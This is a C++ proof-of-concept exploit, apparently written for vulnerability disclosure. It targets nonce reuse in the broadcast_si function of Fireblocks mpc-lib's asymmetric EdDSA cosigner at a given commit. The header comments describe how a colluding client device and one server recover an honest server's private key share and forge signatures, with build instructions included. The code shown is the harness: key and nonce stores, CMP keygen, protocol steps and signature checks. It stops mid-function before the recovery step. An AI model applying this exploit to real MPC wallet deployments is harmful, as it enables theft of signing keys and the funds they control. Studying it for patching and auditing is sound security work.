// ============================================================================
//  F-16 PoC -- ephemeral nonce reuse in
//             asymmetric_eddsa_cosigner_server::broadcast_si  (n >= 3)
//  Target : github.com/fireblocks/mpc-lib @ 00ae08b7f1bdbb887aedece384aca2f942aae432
//           src/common/cosigner/asymmetric_eddsa_cosigner_server.cpp
//
//  WHAT IS REAL
//    * libcosigner is the unmodified build of the commit above.
//    * Every protocol party runs the stock library: the client is a stock
//      asymmetric_eddsa_cosigner_client and both servers are stock
//      asymmetric_eddsa_cosigner_server. Nothing is subclassed or patched.
//    * The attacker's code is ORCHESTRATION only: the order in which stock
//      calls are made and what the client hands to them.
//    * Recovered key material is checked two ways: byte for byte against the
//      honest server's stored share, and by verifying a forged signature with
//      OpenSSL EVP, which shares no code with mpc-lib.
//
//  THE DEFECT (asymmetric_eddsa_cosigner_server::broadcast_si, n >= 3)
//    L308  load_signing_data(txid, data)         non-destructive, no stage flag
//    L366  load_preprocessed_data(start_index+i) the ONLY single-use check
//    L389  sig.s = hram * (x + delta) + k        k is the nonce of THIS txid
//    L416  data.sig_data[i].R = sig.R            R grows by the client's R
//    L425  store_signing_data(txid, data, true)  the same k is persisted again
//    Two calls on one txid therefore use one nonce with two different R:
//        s1 - s2 = (hram1 - hram2) * (x_honest + delta)   ->  x_honest
//
//  EXPERIMENTS
//    A  the REPLENISHABLE store as an ordinary pool, all parties honest
//       A5 L258 and A7 L304/334/346/354/368/390: every replay assertion of the
//       bundled test, each one enforced by the store
//    B  the attack: the client plus one server against another server
//       B1 honest 11 SHA-512  B2 honest 12 SHA-512  B3 honest 11 Keccak
//       B4 honest 12 Keccak   B5 honest 11, empty path (master key)
//       B6 n = 4: each of the two honest servers, one session each
//    C  inside B: the spent nonce is still in what the library persists
//    D  controls: CREATE_ONCE, SINGLE_USE_INDEX, no refill, one batch per
//       key, n = 2; and the spent nonce is kept whatever the store does
//    E  three attack sessions in a row on one key
//
//  WHAT THE ATTACKER IS
//    The client device plus ONE server. In B1-B5 that leaves exactly one
//    honest share, so the recovered share completes the master key. For larger
//    quorums (B6) every remaining server falls to its own two-call session.
//
//  EXIT CODE
//    0  every assertion held (attack reproduced under B/E, blocked under D)
//    1  an assertion failed. If no attack in B/E reproduced, the library under
//       test refuses a second broadcast_si on one txid even when the store
//       takes a new batch (i.e. it is patched).
//
//  BUILD / RUN   (OpenSSL 3; tested with 3.6.4, macOS arm64 and the Release
//                 library, -O3 -DNDEBUG; 15-25 s, 6 CMP keygens)
//    git clone https://github.com/fireblocks/mpc-lib && cd mpc-lib
//    git checkout 00ae08b7f1bdbb887aedece384aca2f942aae432
//    cmake -S . -B build-release -DCMAKE_BUILD_TYPE=Release && cmake --build build-release -j
//    c++ -std=c++17 -O2 -DNDEBUG f16_asym_eddsa_nonce_reuse_poc.cpp \
//        -I include -I build-release/src/common -L build-release/src/common -lcosigner \
//        $(pkg-config --cflags --libs openssl) -o f16_poc
//    LD_LIBRARY_PATH=$PWD/build-release/src/common ./f16_poc      # Linux
//    DYLD_LIBRARY_PATH=$PWD/build-release/src/common ./f16_poc     # macOS
//    On macOS with Homebrew, build the library and this file against the SAME
//    OpenSSL: add -DOPENSSL_ROOT_DIR=$(brew --prefix openssl@3) to cmake and
//    replace $(pkg-config ...) by -I$(brew --prefix openssl@3)/include
//    -L$(brew --prefix openssl@3)/lib.
//    add -v to also print the library's own log lines
// ============================================================================

#define OPENSSL_SUPPRESS_DEPRECATED 1
#include <openssl/bn.h>
#include <openssl/evp.h>
#include <openssl/rand.h>

#include "blockchain/mpc/hd_derive.h"
#include "cosigner/asymmetric_eddsa_cosigner_client.h"
#include "cosigner/asymmetric_eddsa_cosigner_server.h"
#include "cosigner/cmp_key_persistency.h"
#include "cosigner/cmp_setup_service.h"
#include "cosigner/cosigner_exception.h"
#include "cosigner/mpc_globals.h"
#include "cosigner/platform_service.h"
#include "cosigner/types.h"
#include "crypto/ed25519_algebra/ed25519_algebra.h"
#include "logging/logging_t.h"

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cstdio>
#include <cstring>
#include <functional>
#include <map>
#include <memory>
#include <optional>
#include <set>
#include <shared_mutex>
#include <string>
#include <vector>

namespace fbc = fireblocks::common::cosigner;
using fbc::byte_vector_t;
using fbc::cosigner_exception;
using fbc::eddsa_commitment;
using fbc::eddsa_signature;
using fbc::elliptic_curve_point;
using fbc::elliptic_curve_scalar;

static const std::string TENANT_ID("f16-poc-tenant");
static const uint64_t CLIENT_ID = 12345678; // the id the repo's test uses
static const uint64_t SERVER_A = 11;
static const uint64_t SERVER_B = 12;
static const uint32_t POOL_SIZE = 4;
static const char* const ED25519_L_HEX = "1000000000000000000000000000000014def9dea2f79cd65812631a5cf5d3ed";

// ----------------------------------------------------------------- assertions
static bool g_verbose = false;
static int g_checks = 0;
static int g_failed = 0;

static void report(const char* label, bool ok, const char* detail = "")
{
    ++g_checks;
    if (!ok)
        ++g_failed;
    printf("    [%s] %s%s%s\n", ok ? " ok " : "FAIL", label, detail[0] ? "  --  " : "", detail);
}

#define CHECK(label, cond)                                 \
    do                                                     \
    {                                                      \
        report(label, (cond));                             \
    }                                                      \
    while (0)

#define CHECKD(label, cond, ...)                           \
    do                                                     \
    {                                                      \
        const bool ok_ = (cond);                           \
        char detail_[1024];                                \
        snprintf(detail_, sizeof(detail_), __VA_ARGS__);   \
        report(label, ok_, detail_);                       \
    }                                                      \
    while (0)

static void header(const std::string& title)
{
    printf("\n==============================================================================\n %s\n", title.c_str());
    printf("==============================================================================\n");
}

// ----------------------------------------------------------------- lib logging
static std::atomic<size_t> g_lib_errors{0};

static void lib_log_cb(int level, const char*, int, const char*, const char* message, void*)
{
    if (!message)
        return;
    if (level >= COSIGNER_LOG_LEVEL_ERROR)
        ++g_lib_errors;
    if (g_verbose)
        printf("        (lib) %s\n", message);
}

// ----------------------------------------------------------------- small utils
static std::string hex(const void* p, size_t n)
{
    static const char* digits = "0123456789abcdef";
    const uint8_t* b = (const uint8_t*)p;
    std::string s;
    for (size_t i = 0; i < n; ++i)
    {
        s.push_back(digits[b[i] >> 4]);
        s.push_back(digits[b[i] & 15]);
    }
    return s;
}

static bool all_zero(const uint8_t* p, size_t n)
{
    for (size_t i = 0; i < n; ++i)
        if (p[i])
            return false;
    return true;
}

static double msec_since(const std::chrono::steady_clock::time_point& t0)
{
    return (double)std::chrono::duration_cast<std::chrono::microseconds>(std::chrono::steady_clock::now() - t0).count() / 1000.0;
}

static const char* code_name(cosigner_exception::exception_code c)
{
    switch (c)
    {
        case cosigner_exception::INVALID_TRANSACTION: return "INVALID_TRANSACTION";
        case cosigner_exception::INVALID_PRESIGNING_INDEX: return "INVALID_PRESIGNING_INDEX";
        case cosigner_exception::INVALID_PARAMETERS: return "INVALID_PARAMETERS";
        case cosigner_exception::INTERNAL_ERROR: return "INTERNAL_ERROR";
        case cosigner_exception::BAD_KEY: return "BAD_KEY";
        default: return "OTHER";
    }
}

// One library call and its outcome. lib_error_lines counts the ERROR-level
// lines mpc-lib itself logged during the call ("0 aborts" = ok && 0 lines).
struct call_result
{
    bool ok = false;
    cosigner_exception::exception_code code = cosigner_exception::GENERIC_ERROR;
    std::string what;
    size_t lib_error_lines = 0;
};

static call_result ok_result()
{
    call_result r;
    r.ok = true;
    return r;
}

template <class F>
static call_result invoke(F&& f)
{
    call_result r;
    const size_t before = g_lib_errors.load();
    try
    {
        f();
        r.ok = true;
    }
    catch (const cosigner_exception& e)
    {
        r.code = e.error_code();
        r.what = e.what();
    }
    catch (const std::exception& e)
    {
        r.what = e.what();
    }
    r.lib_error_lines = g_lib_errors.load() - before;
    return r;
}

static std::string describe(const call_result& r)
{
    return r.ok ? std::string("ok") : (std::string("threw ") + code_name(r.code));
}

// ----------------------------------------------------------------- key store
// In-memory key store with the same semantics as setup_persistency in the
// repo's test/cosigner/setup_test.cpp. The oracle_* accessors exist so the PoC
// can read a party's persistent state for its assertions.
class key_store final : public fbc::cmp_setup_service::setup_key_persistency
{
public:
    void oracle_share(const std::string& key_id, elliptic_curve_scalar& out) const
    {
        cosigner_sign_algorithm a = (cosigner_sign_algorithm)-1;
        load_key(key_id, a, out.data);
    }
    fbc::cmp_key_metadata oracle_metadata(const std::string& key_id) const
    {
        fbc::cmp_key_metadata m;
        load_key_metadata(key_id, m, true);
        return m;
    }

private:
    struct key_info
    {
        cosigner_sign_algorithm algorithm = (cosigner_sign_algorithm)-1;
        elliptic_curve_scalar private_key{};
        std::optional<fbc::cmp_key_metadata> metadata;
        fbc::auxiliary_keys aux_keys;
    };

    bool key_exist(const std::string& key_id) const override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        return _keys.count(key_id) != 0;
    }
    void load_key(const std::string& key_id, cosigner_sign_algorithm& algorithm, elliptic_curve256_scalar_t& private_key) const override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _keys.find(key_id);
        if (it == _keys.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        memcpy(private_key, it->second.private_key.data, sizeof(elliptic_curve256_scalar_t));
        algorithm = it->second.algorithm;
    }
    const std::string get_tenantid_from_keyid(const std::string&) const override { return TENANT_ID; }
    void load_key_metadata(const std::string& key_id, fbc::cmp_key_metadata& metadata, bool) const override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _keys.find(key_id);
        if (it == _keys.end() || !it->second.metadata)
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        metadata = *it->second.metadata;
    }
    void load_auxiliary_keys(const std::string& key_id, fbc::auxiliary_keys& aux) const override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _keys.find(key_id);
        if (it == _keys.end())
            throw cosigner_exception(cosigner_exception::BAD_KEY);
        aux = it->second.aux_keys;
    }
    void store_key(const std::string& key_id, cosigner_sign_algorithm algorithm, const elliptic_curve256_scalar_t& private_key, uint64_t) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        auto& info = _keys[key_id];
        memcpy(info.private_key.data, private_key, sizeof(elliptic_curve256_scalar_t));
        info.algorithm = algorithm;
    }
    void store_key_metadata(const std::string& key_id, const fbc::cmp_key_metadata& metadata, bool allow_override) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        auto& info = _keys[key_id];
        if (!allow_override && info.metadata)
            throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        info.metadata = metadata;
    }
    void store_auxiliary_keys(const std::string& key_id, const fbc::auxiliary_keys& aux) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _keys[key_id].aux_keys = aux;
    }
    void store_keyid_tenant_id(const std::string&, const std::string&) override {}
    void store_setup_data(const std::string& key_id, const fbc::setup_data& metadata, bool) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _setup_data[key_id] = metadata;
    }
    void load_setup_data(const std::string& key_id, fbc::setup_data& metadata) override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        if (!_setup_data.count(key_id))
            throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        metadata = _setup_data[key_id];
    }
    void store_setup_commitments(const std::string& key_id, const std::map<uint64_t, fbc::commitment>& commitments) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        if (_commitments.count(key_id))
            throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
        _commitments[key_id] = commitments;
    }
    void load_setup_commitments(const std::string& key_id, std::map<uint64_t, fbc::commitment>& commitments) override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        commitments = _commitments[key_id];
    }
    void delete_temporary_key_data(const std::string& key_id, bool delete_key) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _setup_data.erase(key_id);
        _commitments.erase(key_id);
        if (delete_key)
            _keys.erase(key_id);
    }

    mutable std::shared_mutex _mutex;
    std::map<std::string, key_info> _keys;
    std::map<std::string, fbc::setup_data> _setup_data;
    std::map<std::string, std::map<uint64_t, fbc::commitment>> _commitments;
};

// ----------------------------------------------------------------- platform
// Same shape as asymmetric_eddsa_platform in the repo's eddsa_offline_test.cpp:
// one id per party, is_client_id() true for the client device only, and the
// EdDSA hash flag chosen by the experiment.
class platform final : public fbc::platform_service
{
public:
    explicit platform(uint64_t id) : _id(id) {}
    bool keccak = false;

private:
    void gen_random(size_t len, uint8_t* out) const override
    {
        if (RAND_bytes(out, (int)len) != 1)
            throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    }
    const std::string get_current_tenantid() const override { return TENANT_ID; }
    uint64_t get_id_from_keyid(const std::string&) const override { return _id; }
    void derive_initial_share(const fbc::share_derivation_args&, cosigner_sign_algorithm, elliptic_curve256_scalar_t*) const override { abort(); }
    byte_vector_t encrypt_for_player(const uint64_t, const byte_vector_t& data, const std::optional<std::string>&) const override { return data; }
    byte_vector_t decrypt_message(const byte_vector_t& encrypted_data) const override { return encrypted_data; }
    bool backup_key(const std::string&, cosigner_sign_algorithm, const elliptic_curve256_scalar_t&, const fbc::cmp_key_metadata&, const fbc::auxiliary_keys&) override { return true; }
    void on_start_signing(const std::string&, const std::string&, const fbc::signing_data&, const std::string&, const std::set<std::string>&, const signing_type) override {}
    void prepare_for_signing(const std::string&, const std::string) override {}
    void fill_signing_info_from_metadata(const std::string&, std::vector<uint32_t>& flags) const override
    {
        for (auto& f : flags)
            f = 0;
    }
    void fill_eddsa_signing_info_from_metadata(std::vector<fbc::eddsa_signature_data>& info, const std::string&) const override
    {
        for (auto& i : info)
            i.flags = keccak ? fbc::EDDSA_KECCAK : fbc::NONE;
    }
    void fill_bam_signing_info_from_metadata(std::vector<fbc::bam_signing_properties>&, const std::string&) const override {}
    void fill_frost_signing_info_from_metadata(std::vector<fbc::frost_signing_properties>&, const std::string&) const override {}
    bool is_client_id(uint64_t id) const override { return id == CLIENT_ID; }
    void mark_key_setup_in_progress(const std::string&) const override {}
    void clear_key_setup_in_progress(const std::string&) const override {}
    uint64_t now_msec() const override
    {
        return (uint64_t)std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now().time_since_epoch()).count();
    }

    const uint64_t _id;
};

// ----------------------------------------------------------------- client store
// The client device's own nonce store. Mirrors preprocessing_persistency in the
// repo's ecdsa_offline_test.cpp: create is idempotent for the same size, a slot
// may be rewritten, load is an atomic load-and-delete.
class client_pool final : public fbc::asymmetric_eddsa_cosigner_client::preprocessing_persistency
{
public:
    void create_preprocessed_data(const std::string& key_id, uint64_t size) override
    {
        const auto it = _data.find(key_id);
        if (it == _data.end())
            _data.emplace(key_id, std::vector<elliptic_curve_scalar>(size));
        else if (it->second.size() != size)
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
    }
    void store_preprocessed_data(const std::string& key_id, uint64_t index, const elliptic_curve256_scalar_t& k) override
    {
        auto it = _data.find(key_id);
        if (it == _data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size())
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        memcpy(it->second[index].data, k, sizeof(elliptic_curve256_scalar_t));
    }
    void load_preprocessed_data(const std::string& key_id, uint64_t index, elliptic_curve256_scalar_t& k) override
    {
        auto it = _data.find(key_id);
        if (it == _data.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size() || all_zero(it->second[index].data, sizeof(elliptic_curve256_scalar_t)))
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        memcpy(k, it->second[index].data, sizeof(elliptic_curve256_scalar_t));
        OPENSSL_cleanse(it->second[index].data, sizeof(elliptic_curve256_scalar_t));
    }
    void delete_preprocessed_data(const std::string& key_id) override { _data.erase(key_id); }

private:
    std::map<std::string, std::vector<elliptic_curve_scalar>> _data;
};

// ----------------------------------------------------------------- server store
// The integrator's signing_persistency for a server. Everything except the
// presigning pool is a copy of server_persistency in eddsa_offline_test.cpp.
enum class pool_policy
{
    replenishable,
    create_once,
    single_use_index
};

class server_store final : public fbc::asymmetric_eddsa_cosigner_server::signing_persistency
{
public:
    explicit server_store(pool_policy policy) : _policy(policy) {}

    // What the harness can read for its assertions.
    size_t values_served_twice = 0;

    // The nonce the library last handed to store_signing_data for this txid.
    bool persisted_nonce(const std::string& txid, elliptic_curve_scalar& k) const
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _signing.find(txid);
        if (it == _signing.end() || it->second.sig_data.empty())
            return false;
        k = it->second.sig_data[0].k;
        return true;
    }

    void create_preprocessed_data(const std::string& key_id, uint64_t size) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        const auto it = _pool.find(key_id);
        if (it != _pool.end())
        {
            if (_policy == pool_policy::create_once || it->second.size() != size)
                throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
            return; // same key, same pool size: nothing to allocate
        }
        _pool.emplace(key_id, std::vector<eddsa_commitment>(size));
        _written.emplace(key_id, std::vector<bool>(size, false));
    }

    void store_preprocessed_data(const std::string& key_id, uint64_t index, const eddsa_commitment& R_commitment) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        const auto it = _pool.find(key_id);
        if (it == _pool.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size())
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        const bool occupied = !all_zero(it->second[index].data(), it->second[index].size());
        if (_policy == pool_policy::replenishable && occupied)
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION); // never overwrite a live commitment
        if (_policy == pool_policy::single_use_index && _written[key_id][index])
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        it->second[index] = R_commitment;
        _written[key_id][index] = true;
    }

    void load_preprocessed_data(const std::string& key_id, uint64_t index, eddsa_commitment& R_commitment) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        const auto it = _pool.find(key_id);
        if (it == _pool.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        if (index >= it->second.size() || all_zero(it->second[index].data(), it->second[index].size()))
            throw cosigner_exception(cosigner_exception::INVALID_PRESIGNING_INDEX);
        R_commitment = it->second[index];
        if (++_served[R_commitment] > 1)
            ++values_served_twice;
        memset(it->second[index].data(), 0, it->second[index].size()); // the load IS the delete
    }

    void delete_preprocessed_data(const std::string& key_id) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _pool.erase(key_id);
        _written.erase(key_id);
    }

    void store_commitments(const std::string& txid, const std::map<uint64_t, std::vector<eddsa_commitment>>& commitments) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        if (_commitments.find(txid) != _commitments.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        _commitments[txid] = commitments;
    }
    void load_commitments(const std::string& txid, std::map<uint64_t, std::vector<eddsa_commitment>>& commitments) override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _commitments.find(txid);
        if (it == _commitments.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        commitments = it->second;
    }
    void delete_commitments(const std::string& txid) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _commitments.erase(txid);
    }

    void store_signing_data(const std::string& txid, const fbc::asymmetric_eddsa_signing_metadata& data, bool update) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        if (!update && _signing.find(txid) != _signing.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        _signing[txid] = data;
    }
    // Not load-and-delete: the library asks for the same txid in several rounds
    // (decommit_r, broadcast_r, broadcast_si, get_eddsa_signature).
    void load_signing_data(const std::string& txid, fbc::asymmetric_eddsa_signing_metadata& data) override
    {
        std::shared_lock<std::shared_mutex> lock(_mutex);
        const auto it = _signing.find(txid);
        if (it == _signing.end())
            throw cosigner_exception(cosigner_exception::INVALID_TRANSACTION);
        data = it->second;
    }
    void delete_signing_data(const std::string& txid) override
    {
        std::unique_lock<std::shared_mutex> lock(_mutex);
        _signing.erase(txid);
    }

private:
    const pool_policy _policy;
    mutable std::shared_mutex _mutex;
    std::map<std::string, std::vector<eddsa_commitment>> _pool;
    std::map<std::string, std::vector<bool>> _written;
    std::map<eddsa_commitment, size_t> _served;
    std::map<std::string, std::map<uint64_t, std::vector<eddsa_commitment>>> _commitments;
    std::map<std::string, fbc::asymmetric_eddsa_signing_metadata> _signing;
};

// ----------------------------------------------------------------- parties
// One device: its platform, its key store, its own stores, and the two stock
// services it may run. The client only ever calls `client`; the servers only
// ever call `server`.
struct party
{
    party(uint64_t id, pool_policy policy)
        : id(id), plat(id), spool(policy), cmp(plat, keys), client(plat, keys, cpool), server(plat, keys, spool) {}
    const uint64_t id;
    platform plat;
    key_store keys;
    client_pool cpool;
    server_store spool;
    fbc::cmp_setup_service cmp;
    fbc::asymmetric_eddsa_cosigner_client client;
    fbc::asymmetric_eddsa_cosigner_server server;
};

// ----------------------------------------------------------------- keygen
// The 5 CMP setup rounds, exchanged the way setup_test.cpp does it.
static bool cmp_keygen(const std::string& key_id, const std::vector<party*>& players)
{
    std::vector<uint64_t> ids;
    for (const auto& p : players)
        ids.push_back(p->id);
    try
    {
        std::map<uint64_t, fbc::commitment> commits;
        for (const auto& p : players)
            p->cmp.generate_setup_commitments(key_id, TENANT_ID, EDDSA_ED25519, ids, (uint8_t)ids.size(), 0, {}, commits[p->id]);
        std::map<uint64_t, fbc::setup_decommitment> dec;
        for (const auto& p : players)
            p->cmp.store_setup_commitments(key_id, commits, fbc::MPC_PROTOCOL_VERSION, dec[p->id]);
        std::map<uint64_t, fbc::setup_zk_proofs> proofs;
        for (const auto& p : players)
            p->cmp.generate_setup_proofs(key_id, dec, proofs[p->id]);
        std::map<uint64_t, std::map<uint64_t, byte_vector_t>> large; // per player: its paillier large-factor proofs
        for (const auto& p : players)
            p->cmp.verify_setup_proofs(key_id, proofs, large[p->id]);
        for (const auto& p : players)
        {
            std::string pk;
            cosigner_sign_algorithm a = (cosigner_sign_algorithm)-1;
            p->cmp.create_secret(key_id, large, pk, a);
        }
        return true;
    }
    catch (const cosigner_exception& e)
    {
        printf("    keygen failed: %s\n", e.what());
        return false;
    }
}

struct world
{
    std::string key_id;
    std::unique_ptr<party> client;
    std::vector<std::unique_ptr<party>> sv; // the servers, ids SERVER_A, SERVER_A + 1, ...
    bool keygen_ok = false;
    std::vector<party*> servers() const
    {
        std::vector<party*> v;
        for (const auto& s : sv)
            v.push_back(s.get());
        return v;
    }
    std::vector<party*> everyone() const
    {
        std::vector<party*> v{client.get()};
        for (const auto& s : sv)
            v.push_back(s.get());
        return v;
    }
};

// One client device and `n_servers` servers: an (n_servers + 1)-of-(n_servers + 1) key.
static world make_world(const std::string& key_id, size_t n_servers, pool_policy policy)
{
    world w;
    w.key_id = key_id;
    w.client = std::make_unique<party>(CLIENT_ID, policy);
    for (size_t i = 0; i < n_servers; ++i)
        w.sv.push_back(std::make_unique<party>(SERVER_A + i, policy));
    w.keygen_ok = cmp_keygen(key_id, w.everyone());
    return w;
}

// The server the attacker runs alongside the client: the first one that is not the honest server.
static party& colluding_of(const std::vector<party*>& servers, size_t honest_idx)
{
    return *servers[honest_idx == 0 ? 1 : 0];
}

// ----------------------------------------------------------------- protocol steps
struct signing_context
{
    std::string key_id;
    byte_vector_t chaincode;
    std::vector<uint32_t> path;
    byte_vector_t message;
    bool keccak = false;
};

static fbc::signing_data make_signing_data(const signing_context& c)
{
    fbc::signing_data d;
    memcpy(d.chaincode, c.chaincode.data(), sizeof(d.chaincode));
    fbc::signing_block_data block;
    block.data = c.message;
    block.path = c.path;
    d.blocks.push_back(block);
    return d;
}

static std::set<uint64_t> signer_ids(const std::vector<party*>& servers)
{
    std::set<uint64_t> ids{CLIENT_ID};
    for (const auto& s : servers)
        ids.insert(s->id);
    return ids;
}

static call_result client_preprocess(party& client, const std::set<uint64_t>& ids, const std::string& key_id, const std::string& request_id,
                                     uint64_t start, std::vector<eddsa_commitment>& commitments)
{
    commitments.clear(); // the library appends to the vector
    return invoke([&] { client.client.start_signature_preprocessing(TENANT_ID, key_id, request_id, start, 1, POOL_SIZE, ids, commitments); });
}

static call_result deliver_batch(party& server, const std::set<uint64_t>& ids, const std::string& key_id, const std::string& request_id,
                                uint64_t start, const std::vector<eddsa_commitment>& commitments)
{
    return invoke([&] { server.server.store_presigning_data(key_id, request_id, start, 1, POOL_SIZE, ids, CLIENT_ID, commitments); });
}

// One ordinary preprocessing batch: the client generates a fresh nonce at
// `start` and its commitment is delivered to every server.
static call_result batch(party& client, const std::vector<party*>& servers, const std::string& key_id, const std::string& request_id, uint64_t start)
{
    const auto ids = signer_ids(servers);
    std::vector<eddsa_commitment> commitments;
    const call_result r = client_preprocess(client, ids, key_id, request_id, start, commitments);
    if (!r.ok)
        return r;
    for (const auto& s : servers)
    {
        const call_result d = deliver_batch(*s, ids, key_id, request_id, start, commitments);
        if (!d.ok)
            return d;
    }
    return r;
}

struct session
{
    std::map<uint64_t, std::vector<elliptic_curve_point>> server_Rs;
};

// The replay attempts of eddsa_sign() in eddsa_offline_test.cpp: every first
// call is REQUIRE_NOTHROW and the immediate repeat is REQUIRE_THROWS_AS. With
// `replay` set, each repeat is made right after its first call and recorded.
struct replay_results
{
    std::vector<call_result> sign_offline;  // L304  second eddsa_sign_offline on the same txid, per server
    std::vector<call_result> decommit_r;    // L334  second decommit_r, per server
    std::vector<call_result> broadcast_r;   // L346  second broadcast_r, per server
    call_result client_sign;                // L354  second client eddsa_sign_offline
    std::vector<call_result> broadcast_si;  // L368  second broadcast_si, per server
    std::vector<call_result> get_signature; // L390  second get_eddsa_signature, per server
};

// eddsa_sign_offline on every server, then decommit_r and broadcast_r when
// n > 2, the way eddsa_sign() in eddsa_offline_test.cpp does it.
static call_result start_session(const std::vector<party*>& servers, const signing_context& c, const std::string& txid, uint64_t index, session& s,
                                 replay_results* replay = nullptr)
{
    const auto ids = signer_ids(servers);
    std::set<std::string> players;
    for (const auto& id : ids)
        players.insert(std::to_string(id));
    const fbc::signing_data data = make_signing_data(c);

    std::map<uint64_t, std::vector<eddsa_commitment>> commitments;
    std::map<uint64_t, std::vector<elliptic_curve_point>> own_Rs;
    for (const auto& p : servers)
    {
        const call_result r = invoke([&] { p->server.eddsa_sign_offline(c.key_id, txid, data, "", players, ids, index, commitments[p->id], own_Rs[p->id]); });
        if (!r.ok)
            return r;
        if (replay)
        {
            std::vector<eddsa_commitment> again_commitments;
            std::vector<elliptic_curve_point> again_Rs;
            replay->sign_offline.push_back(invoke([&] { p->server.eddsa_sign_offline(c.key_id, txid, data, "", players, ids, index, again_commitments, again_Rs); })); // L304
        }
    }
    if (servers.size() == 1)
    {
        s.server_Rs = std::move(own_Rs);
        return ok_result();
    }

    std::map<uint64_t, std::vector<elliptic_curve_point>> revealed;
    for (const auto& p : servers)
    {
        const call_result r = invoke([&] { p->server.decommit_r(txid, commitments, revealed[p->id]); });
        if (!r.ok)
            return r;
        if (replay)
        {
            std::vector<elliptic_curve_point> again;
            replay->decommit_r.push_back(invoke([&] { p->server.decommit_r(txid, commitments, again); })); // L334
        }
    }
    for (const auto& p : servers)
    {
        uint64_t send_to = 0;
        const call_result r = invoke([&] { p->server.broadcast_r(txid, revealed, s.server_Rs[p->id], send_to); });
        if (!r.ok)
            return r;
        if (replay)
        {
            std::vector<elliptic_curve_point> again;
            uint64_t again_to = 0;
            replay->broadcast_r.push_back(invoke([&] { p->server.broadcast_r(txid, revealed, again, again_to); })); // L346
        }
    }
    return ok_result();
}

static call_result client_sign(party& client, const std::vector<party*>& servers, const signing_context& c, const std::string& txid, uint64_t index,
                               const std::map<uint64_t, std::vector<elliptic_curve_point>>& Rs, std::vector<eddsa_signature>& partial)
{
    const auto ids = signer_ids(servers);
    std::set<std::string> players;
    for (const auto& id : ids)
        players.insert(std::to_string(id));
    return invoke([&] { client.client.eddsa_sign_offline(c.key_id, txid, make_signing_data(c), "", players, ids, index, Rs, partial); });
}

static call_result server_broadcast_si(party& server, const std::string& txid, const std::vector<eddsa_signature>& partial,
                                       std::vector<eddsa_signature>& sigs, std::set<uint64_t>& send_to, bool& final_signature)
{
    return invoke([&] { server.server.broadcast_si(txid, CLIENT_ID, fbc::MPC_PROTOCOL_VERSION, partial, sigs, send_to, final_signature); });
}

// ----------------------------------------------------------------- OpenSSL verify
static bool openssl_ed25519_verify(const uint8_t pub[32], const uint8_t* msg, size_t len, const uint8_t sig[64])
{
    EVP_PKEY* pk = EVP_PKEY_new_raw_public_key(EVP_PKEY_ED25519, nullptr, pub, 32);
    EVP_MD_CTX* md = EVP_MD_CTX_new();
    bool ok = pk && md && EVP_DigestVerifyInit(md, nullptr, nullptr, nullptr, pk) == 1 && EVP_DigestVerify(md, sig, 64, msg, len) == 1;
    EVP_MD_CTX_free(md);
    EVP_PKEY_free(pk);
    return ok;
}

static bool verify(const ed25519_algebra_ctx_t* ed, const uint8_t pub[32], const uint8_t* msg, size_t len, const uint8_t sig[64], bool keccak)
{
    if (keccak) // no independent implementation at hand: mpc-lib's own verifier
        return ed25519_verify(ed, msg, len, sig, pub, 1) != 0;
    return openssl_ed25519_verify(pub, msg, len, sig);
}

// ----------------------------------------------------------------- arithmetic mod L
using bn_ptr = std::unique_ptr<BIGNUM, void (*)(BIGNUM*)>;

static bn_ptr bn_alloc()
{
    return bn_ptr(BN_new(), BN_free);
}
static bn_ptr bn_be(const uint8_t* p, size_t n)
{
    bn_ptr b = bn_alloc();
    BN_bin2bn(p, (int)n, b.get());
    return b;
}
static bn_ptr bn_le(const uint8_t* p, size_t n)
{
    byte_vector_t t(p, p + n);
    std::reverse(t.begin(), t.end());
    return bn_be(t.data(), t.size());
}
static byte_vector_t be_bytes(const BIGNUM* b, size_t n)
{
